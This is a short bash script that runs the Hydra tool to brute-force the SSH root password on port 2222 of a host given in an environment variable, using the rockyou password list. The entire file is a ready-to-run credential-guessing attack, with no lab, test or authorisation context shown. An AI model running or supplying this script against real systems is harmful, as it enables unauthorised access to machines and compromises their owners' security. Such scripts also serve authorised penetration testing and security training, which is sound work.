#!/bin/bash
# Usage: TARGET=1.2.3.4 ROCKYOU=/path/to/rockyou.txt ./hydra_bruteforce.sh
: ${TARGET:?"TARGET variable not set"}
: ${ROCKYOU:?"ROCKYOU variable not set"}

hydra -s 2222 -l root -P "$ROCKYOU" -t 4 ssh://"$TARGET"
